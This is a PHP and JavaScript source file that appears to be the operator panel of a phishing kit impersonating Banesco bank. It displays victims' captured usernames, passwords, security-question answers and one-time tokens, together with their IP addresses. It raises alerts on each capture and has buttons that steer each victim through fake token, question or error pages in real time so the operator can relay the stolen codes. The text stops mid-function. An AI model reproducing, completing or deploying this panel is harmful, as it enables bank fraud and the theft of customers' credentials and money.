<?php
require_once __DIR__ . '/inc/db.php';
ini_set('display_errors', '0');
@ini_set('session.save_path', SESSION_DIR);
@ini_set('session.gc_maxlifetime', 86400);
session_name('BANESCO_PANEL');
session_start();

$ACCIONES = ['ir_clave','ir_preguntas','ir_token','error_usuario','error_clave','error_preguntas','error_token','ir_banco','ninguna'];

function corta($s, $n = 70) {
    $s = (string)$s;
    return function_exists('mb_substr') ? mb_substr($s, 0, $n) : substr($s, 0, $n);
}

function panel_pagina(array $s): array {
    $acc = (string)($s['accion'] ?? 'ninguna');
    if ($acc !== 'ninguna') {
        $err = ['error_usuario'=>'error.php · usuario','error_clave'=>'error.php · clave','error_preguntas'=>'error.php · preguntas','error_token'=>'error.php · token'];
        if (isset($err[$acc])) return [$err[$acc], 'error'];
        $mov = ['ir_clave'=>'clave.php','ir_preguntas'=>'preguntas.php','ir_token'=>'token.php','ir_banco'=>'banesconline.com'];
        if (isset($mov[$acc])) return ['→ ' . $mov[$acc], 'mover'];
    }
    $est = strtolower(trim((string)($s['estado'] ?? '')));
    $mapa = [
        'nuevo' => 'index.php · cargando', '' => 'index.php · cargando',
        'con_usuario' => 'espera.php', 'usuario' => 'espera.php', 'espera' => 'espera.php',
        'con_clave' => 'clave.php', 'clave' => 'clave.php',
        'con_preguntas' => 'preguntas.php', 'preguntas' => 'preguntas.php',
        'con_token' => 'token.php', 'token' => 'token.php',
        'banco' => 'banesconline.com', 'final' => 'banesconline.com',
    ];
    if (isset($mapa[$est])) return [$mapa[$est], ($est === 'nuevo' || $est === '') ? 'carga' : 'vivo'];
    $et = (string)($s['etapa'] ?? 'usuario');
    $porEtapa = ['usuario'=>'espera.php','clave'=>'clave.php','preguntas'=>'preguntas.php','token'=>'token.php'];
    return [$porEtapa[$et] ?? 'espera.php', 'vivo'];
}

if (($_GET['salir'] ?? '') === '1') { session_destroy(); header('Location: panel.php'); exit; }

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    header('Content-Type: application/json; charset=utf-8');
    header('Cache-Control: no-store, max-age=0');
    $a = $_POST['action'] ?? '';

    if ($a === 'login') {
        if (hash_equals(PANEL_PASS, (string)($_POST['pass'] ?? ''))) {
            session_regenerate_id(true);
            $_SESSION['panel'] = 1;
            echo json_encode(['ok' => true]); exit;
        }
        echo json_encode(['ok' => false, 'msg' => 'Clave incorrecta']); exit;
    }

    if (!isset($_SESSION['panel'])) { echo json_encode(['ok' => false, 'auth' => false]); exit; }
    session_write_close();

    if ($a === 'list') {
        $d = db_leer();
        uasort($d, function ($x, $y) {
            $c = (int)($y['creado'] ?? 0) <=> (int)($x['creado'] ?? 0);
            if ($c !== 0) return $c;
            return strcmp((string)($x['vid'] ?? ''), (string)($y['vid'] ?? ''));
        });
        $out = [];
        foreach ($d as $vid => $s) {
            if (!is_array($s)) continue;
            $vid = (string)$vid;
            if ($vid === '') continue;
            $rr = json_decode((string)($s['respuestas'] ?? ''), true);
            [$pg, $pt] = panel_pagina($s);
            $out[$vid] = [
                'vid' => $vid,
                'usuario' => (string)($s['usuario'] ?? ''),
                'clave' => (string)($s['clave'] ?? ''),
                'token' => (string)($s['token'] ?? ''),
                'p1' => (string)($s['p1'] ?? ''),
                'p2' => (string)($s['p2'] ?? ''),
                'r1' => is_array($rr) ? (string)($rr['r1'] ?? '') : '',
                'r2' => is_array($rr) ? (string)($rr['r2'] ?? '') : '',
                'etapa' => (string)($s['etapa'] ?? 'usuario'),
                'estado' => (string)($s['estado'] ?? ''),
                'accion' => (string)($s['accion'] ?? 'ninguna'),
                'ip' => (string)($s['ip'] ?? ''),
                'ua' => corta($s['ua'] ?? ''),
                'creado' => (int)($s['creado'] ?? 0),
                'actualizado' => (int)($s['actualizado'] ?? 0),
                'pagina' => $pg,
                'ptipo' => $pt,
            ];
        }
        echo json_encode(['ok' => true, 'sessions' => $out, 'diag' => db_diagnostico()]); exit;
    }

    if ($a === 'accion') {
        $vid = $_POST['vid'] ?? ''; $acc = $_POST['accion'] ?? '';
        if (vid_valido($vid) && in_array($acc, $ACCIONES, true)) {
            $d = db_leer();
            if (isset($d[$vid])) {
                $c = ['accion' => $acc];
                if ($acc === 'ir_clave') $c['etapa'] = 'clave';
                if ($acc === 'ir_preguntas') $c['etapa'] = 'preguntas';
                if ($acc === 'ir_token') $c['etapa'] = 'token';
                if ($acc !== 'ninguna') $c['rev'] = (int)($d[$vid]['rev'] ?? 0) + 1;
                db_actualizar($vid, $c);
                echo json_encode(['ok' => true]); exit;
            }
        }
        echo json_encode(['ok' => false]); exit;
    }

    if ($a === 'preguntas') {
        $vid = $_POST['vid'] ?? '';
        $p1 = db_u8(trim($_POST['p1'] ?? '')); $p2 = db_u8(trim($_POST['p2'] ?? ''));
        if (vid_valido($vid) && ($p1 !== '' || $p2 !== '')) {
            $d = db_leer();
            if (isset($d[$vid])) {
                db_actualizar($vid, [
                    'p1' => $p1, 'p2' => $p2,
                    'accion' => 'ir_preguntas', 'etapa' => 'preguntas',
                    'rev' => (int)($d[$vid]['rev'] ?? 0) + 1,
                ]);
                echo json_encode(['ok' => true]); exit;
            }
        }
        echo json_encode(['ok' => false, 'msg' => 'Escribe al menos una pregunta']); exit;
    }

    if ($a === 'del') { db_borrar($_POST['vid'] ?? ''); echo json_encode(['ok' => true]); exit; }
    if ($a === 'limpiar') {
        db_actualizar($_POST['vid'] ?? '', ['clave' => '', 'respuestas' => '', 'token' => '', 'accion' => 'ninguna', 'estado' => 'nuevo']);
        echo json_encode(['ok' => true]); exit;
    }
    if ($a === 'vaciar') { db_escribir([]); echo json_encode(['ok' => true]); exit; }

    echo json_encode(['ok' => false]); exit;
}

$logged = isset($_SESSION['panel']);
?><!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Banesco · Panel</title>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&display=swap" rel="stylesheet">
<link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css" rel="stylesheet">
<style>
:root{--bg:#06090f;--s1:#0b1120;--s2:#111827;--border:#1e2d47;--border2:#253552;--text:#e2e8f5;--muted:#64748b;--muted2:#94a3b8;--accent:#007953;--accent2:#00a06e;--blue:#1a6fd4;--green:#10b981;--red:#ef4444;--orange:#f59e0b;--purple:#8b5cf6;--teal:#06b6d4}
*{margin:0;padding:0;box-sizing:border-box;-webkit-tap-highlight-color:transparent}
body{font-family:'Inter',sans-serif;background:var(--bg);color:var(--text);font-size:12px;min-height:100vh;overflow-x:hidden;touch-action:manipulation}
button,a,.tgl,.btn{touch-action:manipulation}
#login{position:fixed;inset:0;background:radial-gradient(ellipse at 50% 0%,#0a1d2c 0%,#060912 70%);display:<?= $logged ? 'none' : 'flex' ?>;align-items:center;justify-content:center;z-index:1000;padding:16px}
.card{background:linear-gradient(145deg,rgba(11,17,32,.96),rgba(17,24,39,.92));border:1px solid rgba(0,121,83,.3);border-radius:22px;padding:44px 40px;width:100%;max-width:380px;box-shadow:0 32px 90px rgba(0,0,0,.7)}
.brand{display:flex;align-items:center;justify-content:center;gap:10px;margin-bottom:18px}
.brand img{height:34px}
.t{text-align:center;font-size:17px;font-weight:800;color:#fff}
.s{text-align:center;font-size:11px;color:var(--muted);margin:4px 0 26px}
.lf label{display:block;font-size:10px;font-weight:700;color:var(--muted);text-transform:uppercase;letter-spacing:.8px;margin-bottom:7px}
.lf input{width:100%;background:rgba(255,255,255,.04);border:1px solid var(--border2);border-radius:11px;padding:13px 15px;color:var(--text);font-size:16px;font-family:inherit;outline:none}
.lf input:focus{border-color:var(--accent);box-shadow:0 0 0 3px rgba(0,121,83,.15)}
.btn-login{width:100%;padding:14px;margin-top:18px;background:linear-gradient(135deg,var(--accent),var(--accent2));color:#fff;border:0;border-radius:11px;font-size:14px;font-weight:700;cursor:pointer;font-family:inherit}
.err{color:var(--red);font-size:11px;text-align:center;margin-top:12px;display:none}
#top{display:flex;align-items:center;gap:10px;background:rgba(11,17,32,.92);backdrop-filter:blur(20px);border-bottom:1px solid var(--border);padding:9px 16px;position:sticky;top:0;z-index:100;flex-wrap:wrap}
#top img{height:24px}
.lname{font-size:13px;font-weight:800;color:#fff}
.lsub{font-size:9px;color:var(--muted);letter-spacing:.6px;text-transform:uppercase}
.right{margin-left:auto;display:flex;align-items:center;gap:7px;flex-wrap:wrap}
.live{width:6px;height:6px;border-radius:50%;background:var(--green);box-shadow:0 0 6px var(--green);animation:pd 2s infinite}
@keyframes pd{0%,100%{opacity:1}50%{opacity:.4}}
.tgl{display:inline-flex;align-items:center;gap:6px;background:rgba(100,116,139,.1);border:1px solid rgba(100,116,139,.2);color:var(--muted2);border-radius:8px;padding:5px 10px;font-size:11px;font-weight:600;cursor:pointer;font-family:inherit;text-decoration:none}
.tgl.on{background:rgba(16,185,129,.12);border-color:rgba(16,185,129,.3);color:#34d399}
.cnt{font-size:11px;color:var(--muted2)}
.cnt b{color:#fff}
.counters{display:flex;gap:8px;padding:12px 16px 0;flex-wrap:wrap}
.cc{background:linear-gradient(145deg,var(--s1),var(--s2));border:1px solid var(--border);border-radius:11px;padding:9px 13px;display:flex;align-items:center;gap:9px;min-width:96px}
.ci{width:30px;height:30px;border-radius:8px;display:flex;align-items:center;justify-content:center;font-size:13px}
.cc .n{font-size:19px;font-weight:800;line-height:1}
.cc .l{font-size:9px;color:var(--muted);margin-top:2px}
.toolbar{display:flex;gap:8px;align-items:center;padding:12px 16px 0;flex-wrap:wrap}
.sb{display:flex;align-items:center;gap:8px;background:rgba(255,255,255,.04);border:1px solid var(--border2);border-radius:9px;padding:7px 11px;flex:1;max-width:320px}
.sb.activo{border-color:rgba(245,158,11,.5);box-shadow:0 0 0 3px rgba(245,158,11,.1)}
.sb i{color:var(--muted);font-size:11px}
.sb input{background:0;border:0;outline:0;color:var(--text);font-size:12px;font-family:inherit;width:100%}
#ocultas{display:none;font-size:10px;font-weight:700;color:var(--orange);background:rgba(245,158,11,.12);border:1px solid rgba(245,158,11,.3);border-radius:20px;padding:3px 9px}

/* lista */
.wrap{padding:12px 16px 40px;overflow-x:auto}
table{width:100%;border-collapse:separate;border-spacing:0 4px;min-width:1120px}
thead th{padding:6px 8px;text-align:center;font-size:9px;font-weight:700;color:var(--muted);text-transform:uppercase;letter-spacing:.7px;white-space:nowrap}
tbody tr{background:var(--s1);transition:background .12s}
tbody tr:hover{background:var(--s2)}
tbody tr.oculto{display:none}
tbody td{padding:7px 8px;text-align:center;vertical-align:middle;font-size:11px;line-height:1.35;border-top:1px solid rgba(30,45,71,.45);border-bottom:1px solid rgba(30,45,71,.45)}
tbody td:first-child{border-left:1px solid rgba(30,45,71,.45);border-radius:8px 0 0 8px;text-align:left;padding-left:10px}
tbody td:last-child{border-right:1px solid rgba(30,45,71,.45);border-radius:0 8px 8px 0;padding-right:8px}
td.acc{min-width:330px;width:330px}
.new{animation:hl 1.5s ease}
@keyframes hl{from{background:rgba(0,121,83,.32)}to{background:var(--s1)}}
.hora{font-size:10px;color:var(--muted);font-variant-numeric:tabular-nums}
.u{color:#fff;font-weight:700;cursor:pointer;border-bottom:1px dashed transparent}
.u:hover{border-bottom-color:currentColor}
.c{color:var(--orange);font-weight:700;cursor:pointer;border-bottom:1px dashed transparent}
.c:hover{border-bottom-color:currentColor}
.tk{color:var(--teal);font-weight:700;cursor:pointer;border-bottom:1px dashed transparent;letter-spacing:.5px}
.tk:hover{border-bottom-color:currentColor}
.r{color:var(--purple);font-size:10px;text-align:left;line-height:1.45;cursor:pointer;min-width:110px}
.dim{color:var(--border2);font-style:italic}
.ip{font-size:9px;color:var(--muted2);max-width:140px;word-break:break-all;text-align:left}
.et{font-size:9px;font-weight:700;text-transform:uppercase;border-radius:20px;padding:2px 7px;white-space:nowrap}
.et.usuario{background:rgba(100,116,139,.12);color:var(--muted2);border:1px solid rgba(100,116,139,.2)}
.et.clave{background:rgba(16,185,129,.12);color:#34d399;border:1px solid rgba(16,185,129,.25)}
.et.preguntas{background:rgba(139,92,246,.12);color:#a78bfa;border:1px solid rgba(139,92,246,.25)}
.et.token{background:rgba(6,182,212,.12);color:#22d3ee;border:1px solid rgba(6,182,212,.25)}
.pg{font-family:monospace;font-size:9px;font-weight:700;white-space:nowrap}
.pg.vivo{color:#60a5fa}
.pg.mover{color:var(--orange)}
.pg.error{color:#f87171}
.pg.carga{color:var(--muted2)}
.g{display:flex;flex-wrap:wrap;gap:5px;justify-content:center;align-items:center}
.btn{display:inline-flex;align-items:center;justify-content:center;gap:5px;border:0;border-radius:7px;padding:7px 10px;font-size:11px;font-weight:600;cursor:pointer;font-family:inherit;white-space:nowrap;line-height:1}
.btn i{font-size:11px}
.btn:hover{filter:brightness(1.2)}
.btn:active{transform:translateY(1px)}
.b-green{background:rgba(16,185,129,.16);color:#34d399;border:1px solid rgba(16,185,129,.28)}
.b-purple{background:rgba(139,92,246,.16);color:#a78bfa;border:1px solid rgba(139,92,246,.28)}
.b-teal{background:rgba(6,182,212,.16);color:#22d3ee;border:1px solid rgba(6,182,212,.3)}
.b-red{background:rgba(239,68,68,.15);color:#f87171;border:1px solid rgba(239,68,68,.26)}
.b-blue{background:rgba(26,111,212,.18);color:#60a5fa;border:1px solid rgba(26,111,212,.3)}
.b-muted{background:rgba(100,116,139,.12);color:var(--muted2);border:1px solid rgba(100,116,139,.2)}
.btn.ico{padding:7px 9px}
#empty,#sinmatch{display:none;flex-direction:column;align-items:center;padding:50px 20px;color:var(--muted);gap:10px;text-align:center}
#empty i,#sinmatch i{font-size:36px;opacity:.25}
#sinmatch b{color:var(--orange)}
.ov{position:fixed;inset:0;background:rgba(0,0,0,.75);backdrop-filter:blur(6px);z-index:500;display:none;align-items:center;justify-content:center;padding:16px}
.ov.on{display:flex}
.box{background:linear-gradient(145deg,var(--s1),var(--s2));border:1px solid var(--border2);border-radius:18px;padding:26px 28px;width:100%;max-width:460px;position:relative}
.bt{font-size:15px;font-weight:700;margin-bottom:3px;display:flex;align-items:center;gap:8px}
.bs{font-size:11px;color:var(--muted);margin-bottom:18px}
.bx{position:absolute;top:14px;right:14px;background:rgba(255,255,255,.06);border:1px solid var(--border);color:var(--muted);border-radius:8px;width:27px;height:27px;cursor:pointer;font-size:12px}
.mf{margin-bottom:13px}
.mf label{display:block;font-size:10px;font-weight:600;color:var(--muted);letter-spacing:.5px;text-transform:uppercase;margin-bottom:6px}
.mf input{width:100%;background:rgba(255,255,255,.04);border:1px solid var(--border2);border-radius:9px;padding:11px 13px;color:var(--text);font-size:16px;font-family:inherit;outline:none}
.mf input:focus{border-color:var(--purple);box-shadow:0 0 0 3px rgba(139,92,246,.13)}
.acts{display:flex;gap:8px;margin-top:18px}
.acts .btn{flex:1;justify-content:center;padding:10px;font-size:11px}
#toast{position:fixed;bottom:22px;right:22px;background:rgba(11,17,32,.96);border:1px solid var(--border2);border-radius:11px;padding:12px 17px;font-size:12px;font-weight:600;box-shadow:0 8px 30px rgba(0,0,0,.5);z-index:900;opacity:0;transform:translateY(10px);transition:all .28s;pointer-events:none}
#toast.on{opacity:1;transform:translateY(0)}

@media (max-width:1100px){
  .wrap{padding:10px 10px 40px}
  td.acc{min-width:300px;width:300px}
  .btn{padding:6px 8px;font-size:10px}
}
</style>
</head>
<body>

<div id="toast"></div>

<div id="login">
 <div class="card">
  <div class="brand"><img src="logo.png" onerror="this.style.display='none'"><span style="font-size:18px;font-weight:800;color:#fff">BANESCO</span></div>
  <div class="t">Panel de Control</div>
  <div class="s">Sesiones en tiempo real</div>
  <div class="lf"><label>Clave de acceso</label><input type="password" id="pass" placeholder="••••••••" autocomplete="current-password"></div>
  <button type="button" class="btn-login" onclick="doLogin()"><i class="fas fa-sign-in-alt"></i> Ingresar</button>
  <div class="err" id="lerr"></div>
 </div>
</div>

<div id="panel" style="display:<?= $logged ? 'block' : 'none' ?>">
 <div id="top">
  <img src="logo.png" onerror="this.style.display='none'">
  <div><div class="lname">BANESCO PANEL</div><div class="lsub">Control · Live</div></div>
  <div style="display:flex;align-items:center;gap:6px;margin-left:10px"><div class="live"></div><span style="font-size:10px;color:var(--green);font-weight:600">EN VIVO</span></div>
  <div class="right">
   <span class="tgl" id="stor" title="Estado del almacenamiento"><i class="fas fa-database"></i> <span id="lstor">…</span></span>
   <button type="button" class="tgl" id="bsnd" onclick="tSnd()"><i class="fas fa-volume-high"></i> <span id="lsnd">Sonido</span></button>
   <button type="button" class="tgl" id="bntf" onclick="tNtf()"><i class="fas fa-bell"></i> <span id="lntf">Avisos</span></button>
   <span class="cnt">Sesiones: <b id="vcnt">0</b></span>
   <a class="tgl" href="panel.php?salir=1"><i class="fas fa-power-off"></i> Salir</a>
  </div>
 </div>

 <div class="counters">
  <div class="cc"><div class="ci" style="background:rgba(26,111,212,.15)"><i class="fas fa-users" style="color:var(--blue)"></i></div><div><div class="n" id="c-tot">0</div><div class="l">Total</div></div></div>
  <div class="cc"><div class="ci" style="background:rgba(16,185,129,.15)"><i class="fas fa-circle" style="color:var(--green);font-size:9px"></i></div><div><div class="n" id="c-clv" style="color:var(--green)">0</div><div class="l">Con clave</div></div></div>
  <div class="cc"><div class="ci" style="background:rgba(139,92,246,.15)"><i class="fas fa-question" style="color:var(--purple)"></i></div><div><div class="n" id="c-prg" style="color:var(--purple)">0</div><div class="l">Respuestas</div></div></div>
  <div class="cc"><div class="ci" style="background:rgba(6,182,212,.15)"><i class="fas fa-shield-halved" style="color:var(--teal)"></i></div><div><div class="n" id="c-tok" style="color:var(--teal)">0</div><div class="l">Tokens</div></div></div>
 </div>

 <div class="toolbar">
  <div class="sb" id="sb"><i class="fas fa-search"></i><input id="q" name="buscar_q" type="text" placeholder="Buscar usuario, clave, IP..." autocomplete="off" autocorrect="off" spellcheck="false" data-lpignore="true" enterkeyhint="search" oninput="filtrar(this.value)"></div>
  <span id="ocultas"></span>
  <button type="button" class="btn b-red" onclick="vaciar()"><i class="fas fa-trash"></i> Limpiar todo</button>
 </div>

 <div class="wrap">
  <div id="empty"><i class="fas fa-satellite-dish"></i><p>Esperando conexiones...</p></div>
  <div id="sinmatch"><i class="fas fa-filter"></i><p>Ninguna sesión coincide con «<b></b>»</p>
    <button type="button" class="btn b-muted" onclick="limpiarFiltro()">Ver todas</button>
  </div>
  <div id="tw" style="display:none">
   <table>
    <thead><tr>
     <th style="text-align:left">HORA</th><th>ETAPA</th><th>PÁGINA</th><th>USUARIO</th><th>CLAVE</th><th>TOKEN</th><th style="text-align:left">RESPUESTAS</th><th>ESTADO</th><th style="text-align:left">IP / NAV</th><th>ACCIONES</th><th>CTRL</th>
    </tr></thead>
    <tbody id="tb"></tbody>
   </table>
  </div>
 </div>
</div>

<div class="ov" id="mod">
 <div class="box">
  <button type="button" class="bx" onclick="closeMod()"><i class="fas fa-times"></i></button>
  <div class="bt"><i class="fas fa-question-circle" style="color:var(--purple)"></i> Preguntas de seguridad</div>
  <div class="bs" id="msub">Se envían al instante</div>
  <div class="mf"><label>Pregunta 1</label><input id="q1" maxlength="120" placeholder="Papá"></div>
  <div class="mf"><label>Pregunta 2</label><input id="q2" maxlength="120" placeholder="¿Cuál es el segundo apellido de su padre o madre?"></div>
  <div class="acts">
   <button type="button" class="btn b-muted" onclick="closeMod()">Cancelar</button>
   <button type="button" class="btn b-purple" onclick="sendPreg()"><i class="fas fa-paper-plane"></i> Enviar</button>
  </div>
 </div>
</div>

<script>
const $ = s => document.querySelector(s);
let DATA = {}, PREV = {}, PRIMERA = true, FILTRO = '', VID_ACT = null, FALLOS = 0;
const VISTOS = new Set();

let BUSCADOR_TOCADO = false;
const qInp = $('#q');
qInp.addEventListener('keydown', () => BUSCADOR_TOCADO = true);
qInp.addEventListener('paste', () => BUSCADOR_TOCADO = true);
qInp.addEventListener('focus', () => BUSCADOR_TOCADO = true);

function antiAutofill(){
  if(BUSCADOR_TOCADO) return;
  if(qInp.value !== ''){ qInp.value = ''; filtrar(''); }
}
window.addEventListener('load', () => { antiAutofill(); setTimeout(antiAutofill, 350); setTimeout(antiAutofill, 1200); });

let actx = null;
function ctx(){ try{ if(!actx) actx = new (window.AudioContext||window.webkitAudioContext)(); if(actx.state==='suspended') actx.resume(); return actx }catch(e){ return null } }
function sndOn(){ return localStorage.getItem('_snd') !== '0' }
function beep(f, d, dur, v, t){
  if(!sndOn()) return; const a = ctx(); if(!a) return;
  const o = a.createOscillator(), g = a.createGain();
  o.type = t || 'sine'; o.frequency.value = f;
  const t0 = a.currentTime + d;
  g.gain.setValueAtTime(0, t0); g.gain.linearRampToValueAtTime(v||.12, t0+.015);
  g.gain.exponentialRampToValueAtTime(.0001, t0+dur);
  o.connect(g); g.connect(a.destination); o.start(t0); o.stop(t0+dur+.02);
}
function tSnd(){
  const on = sndOn(); localStorage.setItem('_snd', on ? '0' : '1');
  if(!on){ ctx(); beep(660,0,.1,.08,'triangle') }
  renderSnd(); toast(on ? 'Sonido desactivado' : 'Sonido activado');
}
function renderSnd(){ const b=$('#bsnd'); if(!b) return; b.classList.toggle('on', sndOn()); $('#lsnd').textContent = sndOn() ? 'Sonido' : 'Mudo'; }

function tNtf(){
  if(!('Notification' in window)) return toast('Sin soporte de avisos');
  if(Notification.permission === 'granted'){
    const on = localStorage.getItem('_ntf') !== '0';
    localStorage.setItem('_ntf', on ? '0' : '1'); renderNtf();
    return toast(on ? 'Avisos desactivados' : 'Avisos activados');
  }
  Notification.requestPermission().then(p => { if(p==='granted'){ localStorage.setItem('_ntf','1'); renderNtf(); toast('Avisos activados') } });
}
function renderNtf(){
  const b=$('#bntf'); if(!b) return;
  const on = 'Notification' in window && Notification.permission==='granted' && localStorage.getItem('_ntf')!=='0';
  b.classList.toggle('on', on);
}
function notify(t, b){
  if(!('Notification' in window) || Notification.permission!=='granted' || localStorage.getItem('_ntf')==='0') return;
  try{ new Notification(t, { body:b, icon:'logo.png', silent:true }) }catch(e){}
}

function toast(m, c){
  const t = $('#toast'); t.textContent = m;
  t.style.color = c ? '#fff' : 'var(--text)';
  t.style.background = c ? c + '22' : '';
  t.style.borderColor = c || 'var(--border2)';
  t.classList.add('on'); clearTimeout(t._x); t._x = setTimeout(()=>t.classList.remove('on'), 2600);
}

async function post(o){
  const fd = new FormData();
  Object.entries(o).forEach(([k,v]) => fd.append(k, v ?? ''));
  try{
    const r = await fetch('panel.php?_=' + Date.now(), { method:'POST', body:fd, cache:'no-store' });
    const txt = await r.text();
    try { return JSON.parse(txt) }
    catch(e){ console.warn('respuesta no JSON:', txt.slice(0, 400)); return { ok:false, roto:true } }
  }catch(e){ return { ok:false, red:true } }
}

function esc(s){ return String(s ?? '').replace(/[&<>"']/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c])) }
function sinTildes(s){ return String(s ?? '').normalize('NFD').replace(/[\u0300-\u036f]/g, '').toLowerCase() }

function doLogin(){
  const p = $('#pass').value.trim();
  post({action:'login', pass:p}).then(r => {
    if(r.ok) location.reload();
    else { const e=$('#lerr'); e.textContent = r.msg || 'Error'; e.style.display='block'; $('#pass').value=''; }
  });
}
$('#pass').addEventListener('keydown', e => { if(e.key==='Enter') doLogin() });

function diff(d){
  Object.keys(d).forEach(vid => {
    const v = d[vid], p = PREV[vid];
    if(!p){ if(!PRIMERA){ beep(587,0,.16,.14); beep(880,.13,.22,.14); notify('Nuevo ingreso', (v.usuario||'sin usuario') + ' · ' + v.ip) } return }
    if(v.clave && v.clave !== p.clave){ beep(520,0,.1,.09,'triangle'); notify('Clave capturada', (v.usuario||'') + ' → ' + v.clave) }
    if(v.token && v.token !== p.token){ beep(900,0,.12,.1,'triangle'); notify('Token capturado', (v.token||'') + ' · ' + (v.usuario||'')) }
    if((v.r1 && v.r1 !== p.r1) || (v.r2 && v.r2 !== p.r2)){ beep(780,0,.1,.09,'triangle'); notify('Respuestas capturadas', [v.r1, v.r2].filter(Boolean).join(' / ')) }
  });
  PRIMERA = false;
  PREV = JSON.parse(JSON.stringify(d));
}

function hora(ts){
  const n = Number(ts) || 0;
  if(!n) return '--:--:--';
  try{ return new Date(n * 1000).toLocaleTimeString('es-VE', { hour:'2-digit', minute:'2-digit', second:'2-digit' }) }
  catch(e){ return '--:--:--' }
}

function celdas(vid, v){
  const et = ['usuario','clave','preguntas','token'].includes(v.etapa) ? v.etapa : 'usuario';
  const usr = v.usuario ? `<span class="u" data-act="cp" data-vid="${vid}" data-f="usuario" title="Copiar usuario">${esc(v.usuario)}</span>` : '<span class="dim">—</span>';
  const clv = v.clave ? `<span class="c" data-act="cp" data-vid="${vid}" data-f="clave" title="Copiar clave">${esc(v.clave)}</span>` : '<span class="dim">—</span>';
  const tk  = v.token ? `<span class="tk" data-act="cp" data-vid="${vid}" data-f="token" title="Copiar token">${esc(v.token)}</span>` : '<span class="dim">—</span>';
  let rs = '<span class="dim">—</span>';
  if(v.r1 || v.r2){
    rs = `<div class="r" data-act="cp" data-vid="${vid}" data-f="resp" title="Copiar respuestas">`;
    if(v.r1) rs += 'R1: ' + esc(v.r1) + '<br>';
    if(v.r2) rs += 'R2: ' + esc(v.r2);
    rs += '</div>';
  }
  return [
    ['Hora', `<div class="hora">${hora(v.creado)}</div>`],
    ['Etapa', `<span class="et ${et}">${et}</span>`],
    ['Página', `<span class="pg ${esc(v.ptipo)}">${esc(v.pagina)}</span>`],
    ['Usuario', usr],
    ['Clave', clv],
    ['Token', tk],
    ['Respuestas', rs],
    ['Estado', `<span style="font-size:9px;color:var(--muted)">${esc(v.estado)}${v.accion && v.accion!=='ninguna' ? ' · ' + esc(v.accion) : ''}</span>`],
    ['IP', `${esc(v.ip)}<br>${esc(v.ua)}…`],
    ['Acciones', `<div class="g">
       <button type="button" class="btn b-green"  data-act="a" data-vid="${vid}" data-a="ir_clave"><i class="fas fa-key"></i> Clave</button>
       <button type="button" class="btn b-purple" data-act="p" data-vid="${vid}"><i class="fas fa-question-circle"></i> Preguntas</button>
       <button type="button" class="btn b-teal"   data-act="a" data-vid="${vid}" data-a="ir_token"><i class="fas fa-shield-halved"></i> Token</button>
       <button type="button" class="btn b-red"    data-act="a" data-vid="${vid}" data-a="error_usuario"><i class="fas fa-times"></i> Err usuario</button>
       <button type="button" class="btn b-red"    data-act="a" data-vid="${vid}" data-a="error_clave"><i class="fas fa-times"></i> Err clave</button>
       <button type="button" class="btn b-red"    data-act="a" data-vid="${vid}" data-a="error_preguntas"><i class="fas fa-times"></i> Err preguntas</button>
       <button type="button" class="btn b-red"    data-act="a" data-vid="${vid}" data-a="error_token"><i class="fas fa-times"></i> Err token</button>
       <button type="button" class="btn b-blue"   data-act="a" data-vid="${vid}" data-a="ir_banco"><i class="fas fa-university"></i> Banco</button>
     </div>`],
    ['Control', `<div class="g">
       <button type="button" class="btn b-blue ico"  data-act="cpall" data-vid="${vid}" title="Copiar ficha"><i class="fas fa-copy"></i></button>
       <button type="button" class="btn b-muted ico" data-act="limpiar" data-vid="${vid}" title="Limpiar datos"><i class="fas fa-broom"></i></button>
       <button type="button" class="btn b-red ico"   data-act="del" data-vid="${vid}" title="Borrar sesión"><i class="fas fa-trash"></i></button>
     </div>`],
  ];
}

function crearFila(vid, v){
  const tr = document.createElement('tr');
  tr.dataset.vid = vid;
  if(!VISTOS.has(vid)){ tr.className = 'new'; VISTOS.add(vid) }

  let lista = null;
  try { lista = celdas(vid, v) } catch(e){ console.warn('celdas', vid, e) }

  if(!Array.isArray(lista) || !lista.length){
    const td = document.createElement('td');
    td.colSpan = 11; td.dataset.l = ''; td.style.color = '#f87171';
    td.textContent = 'No se pudo dibujar ' + vid;
    tr.appendChild(td);
    return tr;
  }

  lista.forEach(([lbl, html]) => {
    const td = document.createElement('td');
    td.dataset.l = lbl;
    if(lbl === 'IP') td.className = 'ip';
    if(lbl === 'Acciones') td.className = 'acc';
    td.innerHTML = html;
    tr.appendChild(td);
  });
  return tr;
}

function pintar(d){
  const vids = Object.keys(d).filter(k => k && d[k] && typeof d[k] === 'object');
  $('#c-tot').textContent = vids.length;
  $('#c-clv').textContent = vids.filter(k => d[k].clave).length;
  $('#c-prg').textContent = vids.filter(k => d[k].r1 || d[k].r2).length;
  $('#c-tok').textContent = vids.filter(k => d[k].token).length;
  $('#vcnt').textContent = vids.length;

  const tb = $('#tb');
  tb.innerHTML = '';

  if(!vids.length){
    $('#empty').style.display = 'flex';
    $('#tw').style.display = 'none';
    $('#sinmatch').style.display = 'none';
    return;
  }
  $('#empty').style.display = 'none';
  $('#tw').style.display = 'block';

  const frag = document.createDocumentFragment();
  vids.forEach(vid => frag.appendChild(crearFila(vid, d[vid])));
  tb.appendChild(frag);

  if(tb.children.length !== vids.length){
    console.warn('filas creadas:', tb.children.length, 'esperadas:', vids.length);
    tb.innerHTML = vids.map(vid => `<tr><td data-l="" colspan="11">${esc(vid)} · ${esc(d[vid].usuario)} · ${esc(d[vid].clave)}</td></tr>`).join('');
  }

  filtrar(FILTRO);
}

function filtrar(q){
  FILTRO = (q || '').trim();
  const f = sinTildes(FILTRO);
  const filas = document.querySelectorAll('#tb tr');
  let ocultas = 0;

  filas.forEach(tr => {
    const coincide = !f || sinTildes(tr.textContent).includes(f);
    tr.classList.toggle('oculto', !coincide);
    if(!coincide) ocultas++;
  });

  const hay = filas.length > 0;
  const badge = $('#ocultas');
  const aviso = $('#sinmatch');

  if(f && hay && ocultas === filas.length){
    aviso.style.display = 'flex';
    aviso.querySelector('b').textContent = FILTRO;
  } else {
    aviso.style.display = 'none';
  }

  if(f && ocultas){
    badge.style.display = 'inline-block';
    badge.textContent = ocultas + ' ocultas';
  } else {
    badge.style.display = 'none';
  }
  $('#sb').classList.toggle('activo', !!f);
}

function limpiarFiltro(){
